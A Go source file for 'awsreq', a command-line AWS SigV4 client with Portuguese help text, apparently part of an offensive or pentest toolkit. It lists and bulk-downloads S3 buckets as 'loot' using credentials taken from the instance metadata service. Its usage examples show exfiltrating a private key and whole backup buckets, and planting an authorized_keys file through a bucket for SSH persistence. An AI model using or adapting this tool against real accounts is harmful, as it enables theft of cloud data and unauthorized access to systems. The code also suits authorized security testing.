package main

import (
	"bytes"
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/hex"
	"encoding/xml"
	"flag"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"os/signal"
	"sort"
	"strings"
	"sync"
	"syscall"
	"time"
)

const version = "1.0"

type creds struct {
	key, secret, token string
}

func hmacSHA256(key []byte, data string) []byte {
	h := hmac.New(sha256.New, key)
	h.Write([]byte(data))
	return h.Sum(nil)
}

func sha256hex(b []byte) string {
	s := sha256.Sum256(b)
	return hex.EncodeToString(s[:])
}

func canonicalURI(u *url.URL, service string) string {
	p := u.EscapedPath()
	if p == "" {
		p = "/"
	}
	if service == "s3" {
		return p
	}
	return (&url.URL{Path: p}).EscapedPath()
}

func canonicalQuery(u *url.URL) string {
	q := u.Query()
	keys := make([]string, 0, len(q))
	for k := range q {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	var sb strings.Builder
	for _, k := range keys {
		vals := append([]string(nil), q[k]...)
		sort.Strings(vals)
		for _, v := range vals {
			if sb.Len() > 0 {
				sb.WriteByte('&')
			}
			sb.WriteString(url.QueryEscape(k))
			sb.WriteByte('=')
			sb.WriteString(url.QueryEscape(v))
		}
	}
	return sb.String()
}

func sign(req *http.Request, body []byte, c creds, region, service string, now time.Time) {
	amzDate := now.UTC().Format("20060102T150405Z")
	dateStamp := now.UTC().Format("20060102")
	payloadHash := sha256hex(body)

	req.Header.Set("X-Amz-Date", amzDate)
	req.Header.Set("X-Amz-Content-Sha256", payloadHash)
	if c.token != "" {
		req.Header.Set("X-Amz-Security-Token", c.token)
	}
	if req.Host == "" {
		req.Host = req.URL.Host
	}

	signed := []string{"host"}
	hdrVals := map[string]string{"host": req.Host}
	for k, v := range req.Header {
		lk := strings.ToLower(k)
		if strings.HasPrefix(lk, "x-amz-") || lk == "content-type" {
			signed = append(signed, lk)
			hdrVals[lk] = strings.TrimSpace(strings.Join(v, ","))
		}
	}
	sort.Strings(signed)
	var canonHeaders strings.Builder
	for _, h := range signed {
		canonHeaders.WriteString(h + ":" + hdrVals[h] + "\n")
	}
	signedHeaders := strings.Join(signed, ";")

	canonReq := strings.Join([]string{
		req.Method,
		canonicalURI(req.URL, service),
		canonicalQuery(req.URL),
		canonHeaders.String(),
		signedHeaders,
		payloadHash,
	}, "\n")

	scope := dateStamp + "/" + region + "/" + service + "/aws4_request"
	stringToSign := strings.Join([]string{
		"AWS4-HMAC-SHA256", amzDate, scope, sha256hex([]byte(canonReq)),
	}, "\n")

	kDate := hmacSHA256([]byte("AWS4"+c.secret), dateStamp)
	kRegion := hmacSHA256(kDate, region)
	kService := hmacSHA256(kRegion, service)
	kSigning := hmacSHA256(kService, "aws4_request")
	sig := hex.EncodeToString(hmacSHA256(kSigning, stringToSign))

	req.Header.Set("Authorization", fmt.Sprintf(
		"AWS4-HMAC-SHA256 Credential=%s/%s, SignedHeaders=%s, Signature=%s",
		c.key, scope, signedHeaders, sig))
}

var client = &http.Client{
	Transport: &http.Transport{
		Proxy:               http.ProxyFromEnvironment,
		MaxIdleConns:        100,
		MaxIdleConnsPerHost: 100,
		IdleConnTimeout:     90 * time.Second,
	},
}

func do(ctx context.Context, method, rawURL string, body []byte, c creds, region, service string, extra map[string]string) (int, http.Header, []byte, error) {
	req, err := http.NewRequestWithContext(ctx, method, rawURL, bytes.NewReader(body))
	if err != nil {
		return 0, nil, nil, err
	}
	for k, v := range extra {
		req.Header.Set(k, v)
	}
	sign(req, body, c, region, service, time.Now())
	resp, err := client.Do(req)
	if err != nil {
		return 0, nil, nil, err
	}
	defer resp.Body.Close()
	b, err := io.ReadAll(resp.Body)
	return resp.StatusCode, resp.Header, b, err
}

type listAllBuckets struct {
	Buckets struct {
		Bucket []struct {
			Name         string `xml:"Name"`
			CreationDate string `xml:"CreationDate"`
		} `xml:"Bucket"`
	} `xml:"Buckets"`
	Owner struct {
		DisplayName string `xml:"DisplayName"`
		ID          string `xml:"ID"`
	} `xml:"Owner"`
}

type listObjects struct {
	Name                  string `xml:"Name"`
	IsTruncated           bool   `xml:"IsTruncated"`
	NextContinuationToken string `xml:"NextContinuationToken"`
	Contents              []struct {
		Key          string `xml:"Key"`
		Size         int64  `xml:"Size"`
		LastModified string `xml:"LastModified"`
		StorageClass string `xml:"StorageClass"`
	} `xml:"Contents"`
	CommonPrefixes []struct {
		Prefix string `xml:"Prefix"`
	} `xml:"CommonPrefixes"`
}

func s3Endpoint(endpoint, bucket, region string) string {
	if endpoint != "" {
		e := strings.TrimRight(endpoint, "/")
		if bucket == "" {
			return e
		}
		return e + "/" + bucket
	}
	if bucket == "" {
		if region == "us-east-1" {
			return "https://s3.amazonaws.com"
		}
		return "https://s3." + region + ".amazonaws.com"
	}
	if region == "us-east-1" {
		return "https://" + bucket + ".s3.amazonaws.com"
	}
	return "https://" + bucket + ".s3." + region + ".amazonaws.com"
}

func usage() {
	fmt.Fprintf(os.Stderr, `awsreq %s — cliente AWS SigV4 (S3, STS, qualquer serviço) sem aws-cli nem boto3

USO
  awsreq [creds] <ação>

CREDENCIAIS  (flag vence variável de ambiente)
  -ak <id>         AWS_ACCESS_KEY_ID
  -sk <secret>     AWS_SECRET_ACCESS_KEY
  -st <token>      AWS_SESSION_TOKEN (obrigatório para credencial temporária ASIA...)
  -creds <arq>     arquivo JSON no formato do IMDS
                   ({"AccessKeyId":..,"SecretAccessKey":..,"Token":..})

ALVO
  -region <r>      região                                        (padrão: us-east-1)
  -service <s>     serviço para o escopo da assinatura           (padrão: s3)
  -endpoint <url>  endpoint alternativo, path-style (MinIO, Ceph, R2)

SAÍDA
  -json            NDJSON em stdout (ver ../EVENTOS.md): loot e finding

AÇÕES DE S3
  -ls                      lista os buckets da conta (ListAllMyBuckets)
  -ls-bucket <nome>        lista os objetos do bucket
  -prefix <p>              filtra o -ls-bucket por prefixo
  -get <bucket/chave>      baixa o objeto para stdout (ou para -o)
  -put <bucket/chave>      envia -data ou o arquivo -f para o objeto
  -o <arquivo>             grava a saída de -get em arquivo
  -f <arquivo>             corpo do -put lido de arquivo
  -data <string>           corpo do -put literal

AÇÃO GENÉRICA
  -url <url>       assina e envia para uma URL qualquer
  -X <método>      método HTTP                                   (padrão: GET)
  -H <"K: V">      header extra (repetível)
  -body <string>   corpo da requisição

GERAL
  -c <n>           downloads paralelos em -get-all               (padrão: 20)
  -get-all <b>     baixa TODOS os objetos do bucket para -d
  -d <dir>         diretório de destino do -get-all              (padrão: .)
  -timeout <s>     timeout por requisição                        (padrão: 30)
  -i               imprime status e headers da resposta em stderr
  -h               esta ajuda

EXEMPLOS
  # quem sou eu (STS GetCallerIdentity) com credencial do IMDS salva em creds.json
  awsreq -creds creds.json -service sts \
         -url 'https://sts.amazonaws.com/?Action=GetCallerIdentity&Version=2011-06-15'

  # listar buckets e depois o conteúdo de um deles
  awsreq -creds creds.json -ls
  awsreq -creds creds.json -ls-bucket nexstore-backups

  # baixar uma chave específica e depois o bucket inteiro
  awsreq -creds creds.json -get nexstore-backups/id_rsa -o id_rsa
  awsreq -creds creds.json -get-all nexstore-backups -d loot/

  # subir um arquivo (injeção de authorized_keys via bucket)
  awsreq -creds creds.json -put nexstore-keys/authorized_keys -f mykey.pub

  # MinIO path-style em endpoint interno
  awsreq -ak minioadmin -sk minioadmin -endpoint http://127.0.0.1:9000 -ls
`, version)
}

type headerFlags []string

func (h *headerFlags) String() string     { return strings.Join(*h, ",") }
func (h *headerFlags) Set(s string) error { *h = append(*h, s); return nil }

func fail(format string, a ...any) {
	fmt.Fprintf(os.Stderr, "erro: "+format+"\n", a...)
	jsonEnd(false, fmt.Sprintf(format, a...))
	os.Exit(2)
}

func main() {
	var (
		ak       = flag.String("ak", os.Getenv("AWS_ACCESS_KEY_ID"), "")
		sk       = flag.String("sk", os.Getenv("AWS_SECRET_ACCESS_KEY"), "")
		st       = flag.String("st", os.Getenv("AWS_SESSION_TOKEN"), "")
		credFile = flag.String("creds", "", "")
		region   = flag.String("region", "us-east-1", "")
		service  = flag.String("service", "s3", "")
		endpoint = flag.String("endpoint", "", "")
		ls       = flag.Bool("ls", false, "")
		lsBucket = flag.String("ls-bucket", "", "")
		prefix   = flag.String("prefix", "", "")
		get      = flag.String("get", "", "")
		getAll   = flag.String("get-all", "", "")
		destDir  = flag.String("d", ".", "")
		put      = flag.String("put", "", "")
		outFile  = flag.String("o", "", "")
		inFile   = flag.String("f", "", "")
		data     = flag.String("data", "", "")
		rawURL   = flag.String("url", "", "")
		method   = flag.String("X", "GET", "")
		bodyStr  = flag.String("body", "", "")
		conc     = flag.Int("c", 20, "")
		timeout  = flag.Int("timeout", 30, "")
		showHdr  = flag.Bool("i", false, "")
		help     = flag.Bool("h", false, "")
		_        = func() bool { flag.BoolVar(&jsonOut, "json", false, ""); return true }()
	)
	var hdrs headerFlags
	flag.Var(&hdrs, "H", "")
	flag.Usage = usage
	flag.Parse()
	jsonBegin(os.Args[1:])
	defer jsonEnd(true, "")

	if *help {
		usage()
		os.Exit(0)
	}

	if *credFile != "" {
		b, err := os.ReadFile(*credFile)
		if err != nil {
			fail("lendo -creds: %v", err)
		}
		pick := func(field string) string {
			i := strings.Index(b2s(b), `"`+field+`"`)
			if i < 0 {
				return ""
			}
			rest := b2s(b)[i+len(field)+2:]
			j := strings.Index(rest, `"`)
			if j < 0 {
				return ""
			}
			rest = rest[j+1:]
			k := strings.Index(rest, `"`)
			if k < 0 {
				return ""
			}
			return rest[:k]
		}
		if v := pick("AccessKeyId"); v != "" {
			*ak = v
		}
		if v := pick("SecretAccessKey"); v != "" {
			*sk = v
		}
		if v := pick("Token"); v != "" {
			*st = v
		}
		if v := pick("SessionToken"); v != "" && *st == "" {
			*st = v
		}
	}

	if *ak == "" || *sk == "" {
		fail("faltam credenciais (-ak/-sk, -creds ou AWS_ACCESS_KEY_ID/AWS_SECRET_ACCESS_KEY)")
	}
	c := creds{*ak, *sk, *st}

	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()
	client.Timeout = time.Duration(*timeout) * time.Second

	extra := map[string]string{}
	for _, h := range hdrs {
		p := strings.SplitN(h, ":", 2)
		if len(p) != 2 {
			fail("header inválido: %q (use \"Chave: valor\")", h)
		}
		extra[strings.TrimSpace(p[0])] = strings.TrimSpace(p[1])
	}

	responder := func(status int, hdr http.Header, body []byte) {
		if *showHdr {
			fmt.Fprintf(os.Stderr, "HTTP %d\n", status)
			for k, v := range hdr {
				fmt.Fprintf(os.Stderr, "%s: %s\n", k, strings.Join(v, ","))
			}
			fmt.Fprintln(os.Stderr)
		}
		if status >= 400 {
			fmt.Fprintf(os.Stderr, "HTTP %d\n", status)
		}
		if jsonOut {
			amostra := string(body)
			if len(amostra) > 2000 {
				amostra = amostra[:2000]
			}
			if status < 400 {
				emit("loot", ev{"key": *rawURL + *get, "bytes": len(body), "preview": amostra})
			}
		} else {
			os.Stdout.Write(body)
			if len(body) > 0 && body[len(body)-1] != '\n' {
				fmt.Println()
			}
		}
		if status >= 400 {
			jsonEnd(false, fmt.Sprintf("HTTP %d", status))
			os.Exit(1)
		}
	}

	switch {
	case *rawURL != "":
		status, hdr, body, err := do(ctx, *method, *rawURL, []byte(*bodyStr), c, *region, *service, extra)
		if err != nil {
			fail("%v", err)
		}
		responder(status, hdr, body)

	case *ls:
		u := s3Endpoint(*endpoint, "", *region) + "/"
		status, hdr, body, err := do(ctx, "GET", u, nil, c, *region, "s3", extra)
		if err != nil {
			fail("%v", err)
		}
		if status >= 400 {
			responder(status, hdr, body)
			return
		}
		var out listAllBuckets
		if err := xml.Unmarshal(body, &out); err != nil {
			responder(status, hdr, body)
			return
		}
		fmt.Fprintf(os.Stderr, "owner: %s (%s)\n", out.Owner.DisplayName, out.Owner.ID)
		var nomes []string
		for _, b := range out.Buckets.Bucket {
			nomes = append(nomes, b.Name)
			if !jsonOut {
				fmt.Printf("%s\t%s\n", b.CreationDate, b.Name)
			}
		}
		emit("finding", ev{"ftype": "s3-buckets-listados", "sev": "high",
			"title":  fmt.Sprintf("a credencial lista %d bucket(s) da conta", len(nomes)),
			"detail": "owner " + out.Owner.DisplayName + ": " + strings.Join(nomes, ", ")})

	case *lsBucket != "":
		n := 0
		listBucket(ctx, c, *endpoint, *lsBucket, *region, *prefix, extra, func(key string, size int64, mod string) {
			if !jsonOut {
				fmt.Printf("%s\t%d\t%s\n", mod, size, key)
			}
			if n < 500 {
				emit("loot", ev{"path": *lsBucket + "/" + key, "bytes": size})
			}
			n++
		})
		if n > 0 {
			emit("finding", ev{"ftype": "s3-objetos-listados", "sev": "high",
				"title": fmt.Sprintf("bucket %s legível: %d objeto(s)", *lsBucket, n), "alvo": *lsBucket})
		}

	case *get != "":
		bucket, key, ok := splitKey(*get)
		if !ok {
			fail("-get espera bucket/chave, recebi %q", *get)
		}
		u := s3Endpoint(*endpoint, bucket, *region) + "/" + escapeKey(key)
		status, hdr, body, err := do(ctx, "GET", u, nil, c, *region, "s3", extra)
		if err != nil {
			fail("%v", err)
		}
		if *outFile != "" && status < 400 {
			if err := os.WriteFile(*outFile, body, 0600); err != nil {
				fail("gravando %s: %v", *outFile, err)
			}
			fmt.Fprintf(os.Stderr, "%d bytes -> %s\n", len(body), *outFile)
			emit("loot", ev{"path": *outFile, "key": *get, "bytes": len(body)})
			return
		}
		responder(status, hdr, body)

	case *getAll != "":
		var keys []string
		listBucket(ctx, c, *endpoint, *getAll, *region, *prefix, extra, func(key string, size int64, mod string) {
			keys = append(keys, key)
		})
		if err := os.MkdirAll(*destDir, 0755); err != nil {
			fail("%v", err)
		}
		jobs := make(chan string)
		var wg sync.WaitGroup
		for i := 0; i < *conc; i++ {
			wg.Add(1)
			go func() {
				defer wg.Done()
				for key := range jobs {
					u := s3Endpoint(*endpoint, *getAll, *region) + "/" + escapeKey(key)
					status, _, body, err := do(ctx, "GET", u, nil, c, *region, "s3", extra)
					if err != nil || status >= 400 {
						fmt.Fprintf(os.Stderr, "[!] %s: status=%d err=%v\n", key, status, err)
						continue
					}
					dst := *destDir + "/" + strings.ReplaceAll(key, "/", "_")
					if err := os.WriteFile(dst, body, 0600); err != nil {
						fmt.Fprintf(os.Stderr, "[!] %s: %v\n", key, err)
						continue
					}
					if !jsonOut {
						fmt.Printf("%s\t%d bytes\t-> %s\n", key, len(body), dst)
					}
					emit("loot", ev{"path": dst, "key": *getAll + "/" + key, "bytes": len(body)})
				}
			}()
		}
		for _, k := range keys {
			select {
			case <-ctx.Done():
			case jobs <- k:
			}
		}
		close(jobs)
		wg.Wait()

	case *put != "":
		bucket, key, ok := splitKey(*put)
		if !ok {
			fail("-put espera bucket/chave, recebi %q", *put)
		}
		var payload []byte
		if *inFile != "" {
			b, err := os.ReadFile(*inFile)
			if err != nil {
				fail("lendo -f: %v", err)
			}
			payload = b
		} else {
			payload = []byte(*data)
		}
		u := s3Endpoint(*endpoint, bucket, *region) + "/" + escapeKey(key)
		status, hdr, body, err := do(ctx, "PUT", u, payload, c, *region, "s3", extra)
		if err != nil {
			fail("%v", err)
		}
		fmt.Fprintf(os.Stderr, "PUT %s -> HTTP %d (%d bytes enviados)\n", u, status, len(payload))
		responder(status, hdr, body)

	default:
		usage()
		os.Exit(2)
	}
}

func listBucket(ctx context.Context, c creds, endpoint, bucket, region, prefix string, extra map[string]string, cb func(string, int64, string)) {
	token := ""
	for {
		u := s3Endpoint(endpoint, bucket, region) + "/?list-type=2&max-keys=1000"
		if prefix != "" {
			u += "&prefix=" + url.QueryEscape(prefix)
		}
		if token != "" {
			u += "&continuation-token=" + url.QueryEscape(token)
		}
		status, _, body, err := do(ctx, "GET", u, nil, c, region, "s3", extra)
		if err != nil {
			fail("%v", err)
		}
		if status >= 400 {
			fmt.Fprintf(os.Stderr, "HTTP %d\n%s\n", status, body)
			os.Exit(1)
		}
		var out listObjects
		if err := xml.Unmarshal(body, &out); err != nil {
			fmt.Fprintf(os.Stderr, "resposta não-XML:\n%s\n", body)
			os.Exit(1)
		}
		for _, o := range out.Contents {
			cb(o.Key, o.Size, o.LastModified)
		}
		if !out.IsTruncated || out.NextContinuationToken == "" {
			return
		}
		token = out.NextContinuationToken
	}
}

func splitKey(s string) (string, string, bool) {
	i := strings.Index(s, "/")
	if i <= 0 || i == len(s)-1 {
		return "", "", false
	}
	return s[:i], s[i+1:], true
}

func escapeKey(key string) string {
	parts := strings.Split(key, "/")
	for i, p := range parts {
		parts[i] = strings.ReplaceAll(url.PathEscape(p), "+", "%20")
	}
	return strings.Join(parts, "/")
}

func b2s(b []byte) string { return string(b) }
